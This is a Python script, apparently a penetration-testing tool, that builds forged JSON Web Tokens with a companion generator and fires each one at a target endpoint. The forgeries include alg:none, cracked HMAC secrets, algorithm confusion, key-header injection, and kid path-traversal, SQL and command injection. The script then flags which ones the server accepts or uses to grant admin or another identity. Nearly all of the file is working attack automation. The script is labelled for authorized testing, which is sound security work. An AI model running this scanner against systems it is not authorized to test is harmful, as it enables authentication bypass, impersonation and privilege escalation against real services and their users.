#!/usr/bin/env python3
"""
jwt_scan.py - fire every jwt_payloads.py variant at one endpoint and classify the responses.

For authorized penetration tests only.

Flow:
  1. run jwt_payloads.py (same directory) to build payloads.json
  2. send three CONTROLS first: original token (should be accepted), tampered claims with a
     broken signature, and no token (both should be rejected). The accept/reject oracle is
     derived from those (status class + body similarity) unless --success-regex / --fail-regex
     are given.
  3. send every payload, one request each, rate limited, in generator order
  4. print `id | category | verdict | test`, a per-attack-class summary, write scan_report.json

Verdicts: ACCEPT (looks like the original token's response), ESCALATE (accepted and the body
shows more privilege or a different identity), reject, error.

Examples:
  jwt_scan.py --token eyJ... --url http://127.0.0.1:7077/weak/me
  jwt_scan.py --token eyJ... --url https://t/api/me --header 'X-Api: 1' --impersonate admin
  jwt_scan.py --token eyJ... --url https://t/api/me --pubkey jwks.json --via-reburp
  jwt_scan.py --token eyJ... --url https://t/api/me --dry-run
"""
import argparse
import difflib
import json
import os
import re
import ssl
import subprocess
import sys
import time
import urllib.error
import urllib.request
from urllib.parse import quote

HERE = os.path.dirname(os.path.abspath(__file__))
if HERE not in sys.path:
    sys.path.insert(0, HERE)

import jwt_payloads as J  # noqa: E402  (same-directory generator, reused for forging helpers)

try:  # Component 3, optional
    import jwt_reburp  # noqa: E402
except Exception:  # pragma: no cover - module absent or broken
    jwt_reburp = None

DEFAULT_REBURP = "http://127.0.0.1:9090"

# generator category -> canonical attack class key (see BUILD_CONTRACT)
CLASS_OF = {
    "baseline": "control", "signature": "sig", "alg-none": "none", "weak-secret": "weak",
    "known-secret": "weak", "alg-confusion": "confusion", "psychic-sig": "psychic",
    "jwk-embed": "keyhdr", "jku": "keyhdr", "x5u": "keyhdr", "x5c": "keyhdr",
    "kid-traversal": "kid", "kid-sqli": "kid", "kid-nosqli": "kid", "kid-cmdi": "kid",
    "kid-ssrf": "kid", "claims": "claims", "format": "parser",
}
CLASS_ORDER = ["sig", "none", "weak", "confusion", "psychic", "keyhdr", "kid", "parser",
               "lifecycle", "claims"]
CLASS_DESC = {
    "sig": "no signature check", "none": "alg:none accepted", "weak": "weak/known HMAC secret",
    "confusion": "RS->HS algorithm confusion", "psychic": "ECDSA r=s=0 (CVE-2022-21449)",
    "keyhdr": "jwk/jku/x5u/x5c key injection", "kid": "kid traversal/SQLi/cmdi",
    "parser": "serialization / parser tricks", "lifecycle": "exp/nbf/type not enforced",
    "claims": "claim tampering after a working forge",
}

ESC_RE = re.compile(r"admin|administrator|role.*admin", re.I)
ADMIN_FALSE_RE = re.compile(r'"(?:is_?)?admin"\s*:\s*(?:false|0|"false")', re.I)
WATCH_KEYS = {k for k in (J.ID_KEYS | J.ROLE_KEYS | J.ADMIN_FLAG_KEYS)}

USE_COLOR = False
COL = {"ESCALATE": "\x1b[1;31m", "ACCEPT": "\x1b[1;33m", "reject": "\x1b[2m",
       "error": "\x1b[35m", "": "\x1b[0m"}


def paint(text, verdict):
    return f"{COL[verdict]}{text}\x1b[0m" if USE_COLOR else text


# --------------------------------------------------------------------------- HTTP


class NoRedirect(urllib.request.HTTPRedirectHandler):
    def redirect_request(self, *a, **k):
        return None


def make_opener(insecure):
    handlers = [NoRedirect()]
    if insecure:
        ctx = ssl.create_default_context()
        ctx.check_hostname = False
        ctx.verify_mode = ssl.CERT_NONE
        handlers.append(urllib.request.HTTPSHandler(context=ctx))
    return urllib.request.build_opener(*handlers)


class Resp:
    def __init__(self, status=None, body="", headers=None, ms=0, error=None):
        self.status, self.body, self.headers, self.ms, self.error = status, body, headers or {}, ms, error

    @property
    def len(self):
        return len(self.body)

    def brief(self):
        return {"status": self.status, "len": self.len, "ms": self.ms,
                **({"error": self.error} if self.error else {})}


def send_urllib(opener, req, timeout):
    t0 = time.time()
    try:
        r = urllib.request.Request(req["url"], data=req["body"].encode() if req["body"] else None,
                                   headers=req["headers"], method=req["method"])
        try:
            with opener.open(r, timeout=timeout) as resp:
                status, body, hdrs = resp.status, resp.read(), dict(resp.headers)
        except urllib.error.HTTPError as e:
            status, body, hdrs = e.code, e.read(), dict(e.headers)
        return Resp(status, body.decode("utf-8", "replace"), hdrs, int((time.time() - t0) * 1000))
    except Exception as e:  # URLError, timeout, bad header value, encoding problems
        return Resp(None, "", {}, int((time.time() - t0) * 1000), f"{type(e).__name__}: {e}")


def send_reburp(base, req):
    t0 = time.time()
    try:
        out = jwt_reburp.send(base, dict(req))
        body = out.get("body", "")
        if isinstance(body, (bytes, bytearray)):
            body = bytes(body).decode("utf-8", "replace")
        status = out.get("status")
        if status is None:
            return Resp(None, "", {}, int((time.time() - t0) * 1000), "reburp returned no status")
        return Resp(int(status), body or "", out.get("headers") or {}, int((time.time() - t0) * 1000))
    except Exception as e:
        return Resp(None, "", {}, int((time.time() - t0) * 1000), f"reburp {type(e).__name__}: {e}")


# --------------------------------------------------------------------------- request template


class Template:
    """URL + method + headers + body with the baseline token located inside."""

    def __init__(self, url, method, headers, body, token):
        self.url, self.method, self.body, self.token = url, method, body or "", token
        self.headers = list(headers)  # [(name, value)]
        hay = url + "\n" + self.body + "\n" + "\n".join(v for _, v in self.headers)
        self.injected_default = token not in hay
        if self.injected_default:
            self.headers.append(("Authorization", "Bearer " + token))

    def where(self):
        w = []
        if self.token in self.url:
            w.append("url")
        if any(self.token in v for _, v in self.headers):
            w.append("headers" if not self.injected_default else "Authorization: Bearer (default)")
        if self.token in self.body:
            w.append("body")
        return ", ".join(w)

    def build(self, tok):
        """Request dict for token `tok` (None -> no-token control)."""
        sub = tok if tok is not None else ""
        url = self.url.replace(self.token, quote(sub, safe=".-_~!=") if sub else "")
        heads = {}
        for k, v in self.headers:
            nv = v.replace(self.token, sub)
            if tok is None and nv.strip().lower() in ("", "bearer"):
                continue  # drop an emptied Authorization header
            heads[k] = nv
        heads.setdefault("User-Agent", "jwt-arsenal-scan/1.0")
        return {"url": url, "method": self.method, "headers": heads,
                "body": self.body.replace(self.token, sub)}


# --------------------------------------------------------------------------- oracle


def cls(status):
    return None if status is None else status // 100


_sim_cache = {}


def sim(a, b):
    if a == b:
        return 1.0
    key = (a[:2000], b[:2000])
    if key not in _sim_cache:
        _sim_cache[key] = difflib.SequenceMatcher(None, key[0], key[1], autojunk=False).ratio()
    return _sim_cache[key]


class Oracle:
    def __init__(self, accepted, rejected, success_re=None, fail_re=None):
        self.A, self.R = accepted, [r for r in rejected if r.status is not None]
        self.success_re, self.fail_re = success_re, fail_re

    def usable(self):
        """False when accepted and rejected controls are indistinguishable."""
        if self.success_re or self.fail_re:
            return True
        if self.A.status is None or not self.R:
            return False
        return any(cls(r.status) != cls(self.A.status) or sim(r.body, self.A.body) < 0.9 for r in self.R)

    def accepted(self, r):
        if r.status is None:
            return False
        if self.fail_re and self.fail_re.search(r.body):
            return False
        if self.success_re:
            return bool(self.success_re.search(r.body))
        if self.fail_re:
            return True
        ca = cls(self.A.status)
        if cls(r.status) != ca:
            return False
        same = [x for x in self.R if cls(x.status) == ca]
        if not same:
            return True  # status class alone separates accepted from rejected
        sim_a = sim(r.body, self.A.body)
        sim_r = max(sim(r.body, x.body) for x in same)
        return sim_a > sim_r and sim_r < 0.9

    def escalates(self, r):
        def priv(body):
            return bool(ESC_RE.search(ADMIN_FALSE_RE.sub("", body)))
        if priv(r.body) and not priv(self.A.body):
            return True
        try:
            a, b = json.loads(self.A.body), json.loads(r.body)
        except ValueError:
            return False
        if not isinstance(a, dict) or not isinstance(b, dict):
            return False
        return any(k.lower() in WATCH_KEYS and a.get(k) != b[k] for k in b if k in a) or any(
            k.lower() in WATCH_KEYS and b[k] not in (False, None, "", 0) for k in b if k not in a)


def equivalent(token, orig):
    """True when `token` decodes to the same header, claims and signature bytes as the original."""
    try:
        p, o = token.split("."), orig.split(".")
        if len(p) != 3:
            return False
        return (json.loads(J.b64u_dec(p[0])) == json.loads(J.b64u_dec(o[0]))
                and json.loads(J.b64u_dec(p[1])) == json.loads(J.b64u_dec(o[1]))
                and J.b64u_dec(p[2]) == J.b64u_dec(o[2]))
    except Exception:
        return False


def attack_class(item, verdict_accepted):
    c = CLASS_OF.get(item["category"], item["category"])
    t = item["test"]
    if c == "control":
        return "sig" if "corrupted signature" in t else "control"
    if c == "claims" and "CONTROL" in t:
        return "lifecycle"
    return c


# --------------------------------------------------------------------------- payload generation


def generate(args, token, gen_dir):
    cmd = [sys.executable, os.path.join(HERE, "jwt_payloads.py"), token, "-q", "-o", gen_dir]
    for flag, val in (("--pubkey", args.pubkey), ("--attacker-url", args.attacker_url),
                      ("--collab", args.collab), ("--impersonate", args.impersonate),
                      ("--wordlist", args.wordlist), ("--secret", args.secret),
                      ("--forge", args.forge)):
        if val is not None:
            cmd += [flag, val]
    for c in args.claim or []:
        cmd += ["--claim", c]
    env = dict(os.environ, PYTHONIOENCODING="utf-8")
    p = subprocess.run(cmd, capture_output=True, env=env)
    out = p.stdout.decode("utf-8", "replace")
    if p.returncode != 0:
        sys.exit("[-] payload generator failed:\n" + out + p.stderr.decode("utf-8", "replace"))
    notes = [l for l in out.splitlines() if l.startswith(("[+]", "[-]", "[skip]", "[i]"))]
    with open(os.path.join(gen_dir, "payloads.json")) as f:
        return json.load(f), notes


def fetch_token(opener, url, method, headers, data, timeout):
    """--issue-url helper: POST/GET it and pull a JWT out of the response."""
    req = {"url": url, "method": method, "headers": dict(headers), "body": data or ""}
    r = send_urllib(opener, req, timeout)
    m = re.search(r"eyJ[\w-]+\.[\w-]+\.[\w-]*", r.body)
    if not m:
        sys.exit(f"[-] no JWT found in response from {url} (status {r.status}): {r.error or r.body[:120]}")
    return m.group(0)


# --------------------------------------------------------------------------- main


def build_parser():
    ap = argparse.ArgumentParser(
        description="Fire every jwt_payloads.py variant at an endpoint and report what is accepted.",
        formatter_class=argparse.RawDescriptionHelpFormatter, epilog=__doc__)
    ap.add_argument("--token", help="captured valid JWT (baseline). Omit when --issue-url can mint one")
    ap.add_argument("--url", required=True, help="endpoint that verifies the token (e.g. /me)")
    ap.add_argument("--issue-url", help="login endpoint, POSTed with --issue-data to mint a baseline token "
                                         "when --token is omitted")
    ap.add_argument("--issue-data", default='{"user":"bob"}', help="body for --issue-url (default {\"user\":\"bob\"})")
    ap.add_argument("--method", help="HTTP method (default GET, or POST when --data is given)")
    ap.add_argument("--header", action="append", default=[], metavar="'K: V'",
                    help="extra request header; put the token where it belongs, or it defaults to "
                         "Authorization: Bearer <token>")
    ap.add_argument("--data", help="request body; the baseline token string inside it is replaced too")
    ap.add_argument("--success-regex", help="response body regex that means ACCEPTED (overrides the oracle)")
    ap.add_argument("--fail-regex", help="response body regex that means REJECTED (overrides the oracle)")
    ap.add_argument("--pubkey", help="server public key file (enables alg confusion payloads)")
    ap.add_argument("--attacker-url", help="URL where you host attacker/jwks.json (enables jku payloads)")
    ap.add_argument("--collab", help="OAST host for blind SSRF/cmdi payloads")
    ap.add_argument("--impersonate", help="identity to forge (passed to the generator)")
    ap.add_argument("--claim", action="append", metavar="K=V", help="claim override (passed to the generator)")
    ap.add_argument("--secret", help="known HMAC secret (passed to the generator)")
    ap.add_argument("--wordlist", help="extra secrets for the generator's offline crack")
    ap.add_argument("--forge", help="generator --forge method for claim variants")
    ap.add_argument("--via-reburp", action="store_true", help="send through Burp via jwt_reburp.send()")
    ap.add_argument("--reburp-url", help=f"reburp base URL (default $REBURP_URL or {DEFAULT_REBURP})")
    ap.add_argument("--only", help="comma list of category prefixes to scan (e.g. alg-none,kid)")
    ap.add_argument("-o", "--outdir", default="jwt_scan_out")
    ap.add_argument("--rps", type=float, default=20.0, help="max requests per second (default 20)")
    ap.add_argument("--timeout", type=float, default=15.0)
    ap.add_argument("--insecure", action="store_true", help="do not verify TLS certificates")
    ap.add_argument("--dry-run", action="store_true", help="list payloads only, send nothing")
    ap.add_argument("--hide-reject", action="store_true", help="omit reject rows from the table")
    return ap


def scan_main(argv=None):
    """Run a scan and return the report dict (main() wraps this for the CLI)."""
    global USE_COLOR
    if hasattr(sys.stdout, "reconfigure"):
        sys.stdout.reconfigure(errors="backslashreplace")
    args = build_parser().parse_args(argv)
    USE_COLOR = sys.stdout.isatty() and not os.environ.get("NO_COLOR")
    if USE_COLOR and os.name == "nt":
        os.system("")  # enable VT sequences on the Windows console

    headers = []
    for h in args.header:
        if ":" not in h:
            sys.exit(f"[-] --header expects 'Name: value', got {h!r}")
        k, v = h.split(":", 1)
        headers.append((k.strip(), v.strip()))
    method = (args.method or ("POST" if args.data else "GET")).upper()
    opener = make_opener(args.insecure)

    token = (args.token or "").strip()
    if token.lower().startswith("bearer "):
        token = token[7:].strip()
    if not token:
        if not args.issue_url:
            sys.exit("[-] give --token, or --issue-url to mint one")
        token = fetch_token(opener, args.issue_url, "POST", {"Content-Type": "application/json"},
                            args.issue_data, args.timeout)
        print(f"[*] baseline token minted from {args.issue_url}")
    if len(token.split(".")) != 3:
        sys.exit("[-] --token is not a compact JWS (need 3 dot-separated segments)")
    try:
        payload = json.loads(J.b64u_dec(token.split(".")[1]))
    except Exception as e:
        sys.exit(f"[-] cannot decode token claims: {e}")

    os.makedirs(args.outdir, exist_ok=True)
    gen_dir = os.path.join(args.outdir, "payloads")
    os.makedirs(gen_dir, exist_ok=True)
    items, notes = generate(args, token, gen_dir)
    for n in notes:
        print(n)
    if args.only:
        pref = [x.strip() for x in args.only.split(",") if x.strip()]
        items = [i for i in items if any(i["category"].startswith(p) for p in pref)]
    tpl = Template(args.url, method, headers, args.data, token)
    print(f"[*] target {method} {args.url}  token located in: {tpl.where() or 'nowhere'}")

    if args.dry_run:
        print(f"\n[dry-run] {len(items)} payloads, nothing sent (3 controls would be sent first)\n")
        print(f"{'id':>4} | {'category':<14} | test")
        for i in items:
            print(f"{i['id']:>4} | {i['category']:<14} | {i['test']}")
        return {"target": args.url, "dry_run": True, "payload_count": len(items), "findings": [],
                "vulnerable_classes": []}

    # transport
    reburp_base = args.reburp_url or os.environ.get("REBURP_URL") or DEFAULT_REBURP
    use_reburp = False
    if args.via_reburp:
        if jwt_reburp is None:
            print("[!] --via-reburp: jwt_reburp module not importable; falling back to urllib")
        else:
            try:
                ok = bool(jwt_reburp.available(reburp_base))
            except Exception:
                ok = False
            if ok:
                use_reburp = True
                print(f"[*] sending through reburp at {reburp_base} (traffic lands in Burp)")
            else:
                print(f"[!] --via-reburp: reburp not reachable at {reburp_base}; falling back to urllib")

    interval = 1.0 / args.rps if args.rps > 0 else 0.0
    last = [0.0]

    def fire(tok):
        wait = last[0] + interval - time.time()
        if wait > 0:
            time.sleep(wait)
        req = tpl.build(tok)
        r = send_reburp(reburp_base, req) if use_reburp else send_urllib(opener, req, args.timeout)
        last[0] = time.time()
        return r

    # controls first
    orig_parts = token.split(".")
    tp, _ = J.tamper(payload, {}, [], None)
    flip = orig_parts[2][:10] + ("A" if orig_parts[2][10:11] != "A" else "B") + orig_parts[2][11:] \
        if len(orig_parts[2]) > 12 else "AAAA"
    c_tampered = f"{orig_parts[0]}.{J.seg(tp)}.{flip}"
    r_orig, r_tamp, r_none = fire(token), fire(c_tampered), fire(None)
    warnings = []
    if r_orig.status is None:
        sys.exit(f"[-] baseline request failed: {r_orig.error}")
    sre = re.compile(args.success_regex, re.S) if args.success_regex else None
    fre = re.compile(args.fail_regex, re.S) if args.fail_regex else None
    oracle = Oracle(r_orig, [r_tamp, r_none], sre, fre)
    if not oracle.accepted(r_orig):
        warnings.append("original token does NOT look accepted: expired token or wrong oracle; verdicts unreliable")
    if not oracle.usable():
        warnings.append("accepted and rejected controls look the same: pass --success-regex / --fail-regex")
    if r_tamp.status is not None and oracle.accepted(r_tamp):
        warnings.append("tampered-claims + broken-signature control was ACCEPTED: signature is likely not checked")
    if r_none.status is not None and oracle.accepted(r_none):
        warnings.append("no-token control was ACCEPTED: endpoint may not require auth, scan is meaningless")
    print(f"\n[*] controls: original={r_orig.status}/{r_orig.len}B  tampered+badsig={r_tamp.status}/{r_tamp.len}B"
          f"  no-token={r_none.status}/{r_none.len}B")
    for w in warnings:
        print("[!] " + w)

    baseline = {"original": r_orig.brief(), "tampered_badsig": r_tamp.brief(), "no_token": r_none.brief(),
                "oracle": ("regex override" if (sre or fre) else "status class + body similarity"),
                "token_location": tpl.where(), "transport": "reburp" if use_reburp else "urllib",
                "warnings": warnings}

    findings = []
    print(f"\n{'id':>4} | {'category':<14} | {'verdict':<8} | test")
    print("-" * 100)
    for it in items:
        r = fire(it["token"])
        equiv = equivalent(it["token"], token)
        if r.status is None:
            verdict = "error"
        elif oracle.accepted(r):
            verdict = "ESCALATE" if (not equiv and oracle.escalates(r)) else "ACCEPT"
        else:
            verdict = "reject"
        klass = attack_class(it, verdict != "reject")
        findings.append({"id": it["id"], "category": it["category"], "attack_class": klass,
                         "test": it["test"], "verdict": verdict, "status": r.status, "len": r.len,
                         "ms": r.ms, "equivalent_to_original": equiv, "token": it["token"],
                         **({"error": r.error} if r.error else {})})
        if args.hide_reject and verdict == "reject":
            continue
        t = it["test"] if len(it["test"]) <= 70 else it["test"][:67] + "..."
        if equiv and verdict != "reject":
            t += " (same token, benign)"
        line = f"{it['id']:>4} | {it['category']:<14} | {verdict:<8} | {t}"
        print(paint(line, verdict))

    # per class summary; equivalent tokens and controls prove nothing
    stats = {}
    for f in findings:
        c = f["attack_class"]
        if c == "control":
            continue
        s = stats.setdefault(c, {"tested": 0, "accept": 0, "escalate": 0, "error": 0})
        s["tested"] += 1
        if f["equivalent_to_original"]:
            continue
        if f["verdict"] == "ACCEPT":
            s["accept"] += 1
        elif f["verdict"] == "ESCALATE":
            s["escalate"] += 1
        elif f["verdict"] == "error":
            s["error"] += 1
    vulnerable = [c for c in CLASS_ORDER if c in stats and (stats[c]["accept"] + stats[c]["escalate"])]
    vulnerable += [c for c in stats if c not in CLASS_ORDER and (stats[c]["accept"] + stats[c]["escalate"])]
    # claims acceptance only means something once a forge works; keep it but order it last
    print("\nPer-class summary")
    print(f"{'class':<10} {'tested':>6} {'accept':>6} {'escal':>6} {'error':>6}  meaning")
    for c in CLASS_ORDER + [c for c in stats if c not in CLASS_ORDER]:
        if c not in stats:
            continue
        s = stats[c]
        flag = "VULNERABLE" if c in vulnerable else "ok"
        row = (f"{c:<10} {s['tested']:>6} {s['accept']:>6} {s['escalate']:>6} {s['error']:>6}  "
               f"{CLASS_DESC.get(c, c)} -> {flag}")
        print(paint(row, "ESCALATE" if c in vulnerable and s["escalate"] else "ACCEPT") if c in vulnerable else row)

    report = {"target": args.url, "method": method, "baseline": baseline, "findings": findings,
              "class_stats": stats, "vulnerable_classes": vulnerable}
    path = os.path.join(args.outdir, "scan_report.json")
    with open(path, "w") as f:
        json.dump(report, f, indent=2)
    n_acc = sum(1 for f in findings if f["verdict"] == "ACCEPT" and not f["equivalent_to_original"])
    n_esc = sum(1 for f in findings if f["verdict"] == "ESCALATE")
    n_err = sum(1 for f in findings if f["verdict"] == "error")
    print(f"\n[=] {len(findings)} payloads sent: {n_acc} ACCEPT, {n_esc} ESCALATE, {n_err} error. "
          f"Vulnerable classes: {', '.join(vulnerable) if vulnerable else '(none found)'}")
    print(f"[=] report -> {path}")
    return report


def main(argv=None):
    scan_main(argv)
    return 0


if __name__ == "__main__":
    sys.exit(main())
